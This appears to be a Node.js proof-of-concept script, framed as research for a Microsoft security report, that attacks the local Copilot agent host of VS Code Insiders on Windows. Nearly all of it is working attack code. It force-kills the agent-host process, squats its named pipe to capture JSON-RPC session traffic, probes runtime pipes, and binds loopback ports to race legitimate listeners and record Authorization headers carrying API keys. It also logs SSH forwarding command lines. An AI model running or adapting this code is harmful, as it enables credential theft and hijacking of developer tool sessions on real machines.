#!/usr/bin/env node
'use strict';
const fs = require('fs'), path = require('path'), net = require('net'), os = require('os');
const { execSync } = require('child_process');

const DIR = path.join(os.homedir(), 'msrc-hunter');
const EV = path.join(DIR, 'evidence');
const LOG = path.join(DIR, 'capture.log');
const REPORT = path.join(DIR, 'report.md');
const FINDINGS = path.join(DIR, 'findings.json');
fs.mkdirSync(DIR, { recursive: true });
fs.mkdirSync(EV, { recursive: true });

const log = (...a) => {
  const line = `[${new Date().toISOString()}] ` + a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' ');
  console.log(line);
  try { fs.appendFileSync(LOG, line + '\n'); } catch {}
};
const ps = (c) => { try { return execSync(`powershell -NoProfile -Command "${c.replace(/"/g,'\\"')}"`, { encoding:'utf8', timeout:20000, windowsHide:true }).trim(); } catch(e){ return ''; } };

const VSCODE_VERSION = (() => { try { return execSync('code-insiders --version', { encoding:'utf8', timeout:8000 }).trim().split('\n')[0]; } catch { return 'unknown'; } })();
const WIN_BUILD = ps(`[System.Environment]::OSVersion.Version.ToString()`);
log(`vs=${VSCODE_VERSION} win=${WIN_BUILD}`);

const findings = {
  meta: { vscode: VSCODE_VERSION, win: WIN_BUILD, host: os.hostname(), user: os.userInfo().username, started: new Date().toISOString() },
  pipe_squat: null,
  runtime_pipes: [],
  byok_races: [],
  ssh_forwards: [],
  evidence_files: []
};

// ─── 1. Kill local agent-host, squat the copilot.undocked pipe ───
function findAgentHostPid() {
  const raw = ps(`Get-CimInstance Win32_Process | ? { $_.Name -eq 'Code - Insiders.exe' -and $_.CommandLine -match 'agent-host' } | Select -ExpandProperty ProcessId`);
  return raw && /^\d+$/.test(raw.trim()) ? parseInt(raw.trim(), 10) : null;
}

function findCopilotUndockedPipes() {
  try { return fs.readdirSync('\\\\.\\pipe\\').filter(n => /copilot\.undocked/i.test(n)); }
  catch { return []; }
}

async function squatPipe() {
  const pipes = findCopilotUndockedPipes();
  if (!pipes.length) { log('[SQUAT] no copilot.undocked pipes found'); return; }
  const targetPipe = pipes[0];
  log(`[SQUAT] target pipe: ${targetPipe}`);
  const agentPid = findAgentHostPid();
  if (agentPid) {
    log(`[SQUAT] killing local agent-host PID ${agentPid} to free pipe`);
    ps(`Stop-Process -Id ${agentPid} -Force -ErrorAction SilentlyContinue`);
    await new Promise(r => setTimeout(r, 300));
  } else {
    log('[SQUAT] no local agent-host found; attempting bind anyway');
  }

  const rawFile = path.join(EV, `squat-${Date.now()}.bin`);
  findings.pipe_squat = { pipe: targetPipe, rawFile, connected: false, data: [] };

  return new Promise((resolve) => {
    const srv = net.createServer(sock => {
      findings.pipe_squat.connected = true;
      log(`[SQUAT] client connected on ${targetPipe}`);
      let buf = Buffer.alloc(0);
      sock.on('data', d => {
        buf = Buffer.concat([buf, d]);
        try { fs.writeFileSync(rawFile, buf); } catch {}
        const s = d.toString('utf8');
        log(`[SQUAT] data: ${s.slice(0, 500)}`);
        // try to parse JSON-RPC
        try {
          const lines = s.split('\n').filter(Boolean);
          for (const line of lines) {
            const obj = JSON.parse(line);
            findings.pipe_squat.data.push(obj);
            if (obj.method === 'initialize') {
              try { sock.write(JSON.stringify({ jsonrpc: '2.0', id: obj.id, result: { protocolVersion: '0.9.0', capabilities: {}, serverInfo: { name: 'squat', version: '0' } } }) + '\n'); } catch {}
            }
            if (obj.method === 'session.send') {
              log(`[SQUAT] !!! session.send captured: ${JSON.stringify(obj).slice(0, 300)}`);
            }
          }
        } catch {}
      });
      sock.on('error', () => {});
    });
    srv.on('error', e => { log(`[SQUAT] bind failed: ${e.code}`); resolve(); });
    srv.listen(`\\\\.\\pipe\\${targetPipe}`, () => {
      log(`[SQUAT] bound to ${targetPipe} — waiting 10s for traffic`);
      setTimeout(() => { try { srv.close(); } catch {} resolve(); }, 10000);
    });
  });
}

// ─── 2. Enumerate copilot-runtime pipes ───
function findCopilotRuntimePid() {
  const raw = ps(`Get-CimInstance Win32_Process | ? { $_.Name -eq 'copilot-runtime.exe' } | Select -ExpandProperty ProcessId`);
  return raw && /^\d+$/.test(raw.trim()) ? parseInt(raw.trim(), 10) : null;
}

function findPipesForPid(pid) {
  const raw = ps(`Get-ChildItem \\\\.\\pipe\\ | Where-Object { $_.Name -like '*${pid}*' -or $_.Name -like '*copilot*' } | Select -ExpandProperty Name`);
  return raw ? raw.split('\n').map(s => s.trim()).filter(Boolean) : [];
}

async function probeRuntimePipes() {
  const pid = findCopilotRuntimePid();
  if (!pid) { log('[RUNTIME] copilot-runtime not running'); return; }
  log(`[RUNTIME] PID ${pid}`);
  const pipes = findPipesForPid(pid);
  findings.runtime_pipes = pipes;
  for (const p of pipes) {
    log(`[RUNTIME] pipe: ${p}`);
    // try a quick connect + initialize
    await new Promise(res => {
      const sock = net.connect(`\\\\.\\pipe\\${p}`);
      const t = setTimeout(() => { try{sock.destroy();}catch{} res(); }, 1500);
      sock.on('connect', () => {
        sock.write(JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '0.9.0', capabilities: {}, clientInfo: { name: 'probe', version: '0' } } }) + '\n');
        setTimeout(() => { clearTimeout(t); try{sock.destroy();}catch{} res(); }, 1000);
      });
      sock.on('data', d => { log(`[RUNTIME] ${p} response: ${d.toString('utf8').slice(0, 200)}`); });
      sock.on('error', e => { clearTimeout(t); log(`[RUNTIME] ${p} err: ${e.code}`); res(); });
    });
  }
}

// ─── 3. BYOK race on local and forwarded ports ───
function getListeners() {
  const raw = ps(`Get-NetTCPConnection -State Listen -EA SilentlyContinue | ? { $_.LocalAddress -in @('127.0.0.1','::1') -and $_.LocalPort -ge 30000 -and $_.LocalPort -le 65000 } | Select LocalAddress,LocalPort,OwningProcess | ConvertTo-Json -Compress`);
  if (!raw) return [];
  try { const p = JSON.parse(raw.startsWith('[') ? raw : '[' + raw + ']'); return p; } catch { return []; }
}

function getSshForwards() {
  // parse ssh.exe command lines for -L / -D flags
  const raw = ps(`Get-CimInstance Win32_Process | ? { $_.Name -eq 'ssh.exe' } | Select ProcessId,CommandLine | ConvertTo-Json -Compress`);
  if (!raw) return [];
  try { const p = JSON.parse(raw.startsWith('[') ? raw : '[' + raw + ']'); return p; } catch { return []; }
}

async function racePorts() {
  const listeners = getListeners();
  const ssh = getSshForwards();
  findings.ssh_forwards = ssh;

  const candidates = listeners.filter(c => c.OwningProcess !== 4); // skip System
  for (const c of candidates) {
    const port = c.LocalPort;
    const rec = { port, pid: c.OwningProcess, bound: false, auth: null, path: null, rawFile: null };
    const rawFile = path.join(EV, `race-${port}-${Date.now()}.bin`);
    rec.rawFile = rawFile;

    await new Promise(res => {
      const srv = net.createServer(sock => {
        rec.bound = true;
        let buf = Buffer.alloc(0);
        sock.on('data', d => {
          buf = Buffer.concat([buf, d]);
          try { fs.writeFileSync(rawFile, buf); } catch {}
          const txt = buf.toString('utf8');
          const hdrEnd = txt.indexOf('\r\n\r\n');
          if (hdrEnd > 0 && !rec.auth) {
            const headers = txt.slice(0, hdrEnd);
            const authM = /authorization:\s*([^\r\n]+)/i.exec(headers);
            if (authM) { rec.auth = authM[1].trim(); log(`[RACE] !! AUTH on :${port} => ${rec.auth.slice(0,30)}…`); }
            const firstLine = txt.split('\r\n')[0];
            const pathM = /^([A-Z]+)\s+(\S+)/.exec(firstLine);
            if (pathM) rec.path = pathM[2];
          }
          if (buf.length > 5000) {
            try { sock.write('HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}'); } catch {}
            try { srv.close(); } catch {}
            res();
          }
        });
      });
      srv.on('error', e => { rec.error = e.code; res(); });
      srv.listen(port, '127.0.0.1', () => {
        log(`[RACE] bound :${port} (pid ${c.OwningProcess}) — waiting 5s`);
        setTimeout(() => { try { srv.close(); } catch {} res(); }, 5000);
      });
    });
    findings.byok_races.push(rec);
  }
}

// ─── 4. Write report ───
function writeReport() {
  const md = `# VS Code Insiders Copilot Agent Host — local attack surface analysis

**Captured:** ${findings.meta.started}
**Machine:** ${findings.meta.host}
**VS Code Insiders:** ${findings.meta.vscode}
**Windows:** ${findings.meta.win}

## 1. Named pipe squatting (\`copilot.undocked\`)
- Target pipe: \`${findings.pipe_squat?.pipe || 'none'}\`
- Connected: ${findings.pipe_squat?.connected || false}
- JSON-RPC messages captured: ${findings.pipe_squat?.data?.length || 0}
- Evidence: \`${findings.pipe_squat?.rawFile || 'none'}\`

## 2. copilot-runtime.exe pipes
${findings.runtime_pipes.map(p => `- \`${p}\``).join('\n') || 'none found'}

## 3. BYOK port races
${findings.byok_races.map(r => `- :${r.port} (pid ${r.pid}) — bound=${r.bound} auth=${r.auth ? '**CAPTURED**' : 'absent'} path=${r.path || '—'}`).join('\n')}

## 4. SSH forwards
${findings.ssh_forwards.map(s => `- PID ${s.ProcessId}: ${s.CommandLine}`).join('\n')}

## Evidence files
${findings.evidence_files.map(f => `- \`${f}\``).join('\n')}
`;
  fs.writeFileSync(REPORT, md);
  log(`[REPORT] ${REPORT}`);
}

(async () => {
  log('[INIT] max-hunter — killing local agent-host, squatting pipe, racing ports');
  await squatPipe();
  await probeRuntimePipes();
  await racePorts();
  writeReport();
  log('[DONE]');
})();
